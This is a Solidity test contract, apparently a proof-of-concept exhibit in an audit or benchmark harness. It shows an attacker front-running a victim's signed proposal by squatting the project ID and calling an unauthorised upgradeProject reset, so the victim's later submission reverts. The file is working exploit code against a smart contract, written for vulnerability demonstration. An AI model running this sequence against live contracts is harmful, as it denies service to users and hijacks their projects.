// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L05_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function _sigProposal(bytes32 pid, string memory param, string memory url)
        internal
        view
        returns (bytes memory sig)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, param, url);
        uint256 pk = 0xA11CE; // victim's key
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _submitSigned(bytes32 pid) internal returns (bool ok) {
        string memory param = "cmVjUGFyYW0=";
        string memory url = "https://server.example.com";
        bytes memory sig = _sigProposal(pid, param, url);
        (ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequestWithSig.selector, pid, param, url, sig
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // ---- probe BEFORE: victim's signed proposal submission succeeds ----
        bytes32 pid1 = keccak256(abi.encodePacked("victim-project-1"));
        vm.startPrank(victim);
        bool okBefore = _submitSigned(pid1);
        vm.stopPrank();
        _probe("sigProposalCreate", address(blueprint), abi.encodeWithSelector(blueprint.getProjectInfo.selector, pid1));
        assertTrue(okBefore, "baseline signed submission failed");

        // ---- attack: attacker front-runs victim's pending signed tx for pid2 ----
        // victim has signed and broadcast a tx for pid2 (visible in mempool)
        bytes32 pid2 = keccak256(abi.encodePacked("victim-project-2"));

        // attacker squats the projectId and then resets project state via upgradeProject
        vm.startPrank(attacker);
        blueprint.createProjectIDAndProposalRequest(pid2, "YXR0YWNrUGFyYW0=", "https://attacker.example.com");
        blueprint.upgradeProject(pid2); // unauthorized reset of proposal/deployment/solver state
        vm.stopPrank();

        // ---- probe AFTER: victim's fresh signed submission for pid2 now reverts ----
        vm.startPrank(victim);
        bool okAfter = _submitSigned(pid2);
        vm.stopPrank();
        _probe("sigProposalCreate", address(blueprint), abi.encodeWithSelector(blueprint.getProjectInfo.selector, pid2));
        assertFalse(okAfter, "signed submission still succeeded after attacker reset project state");
    }
}
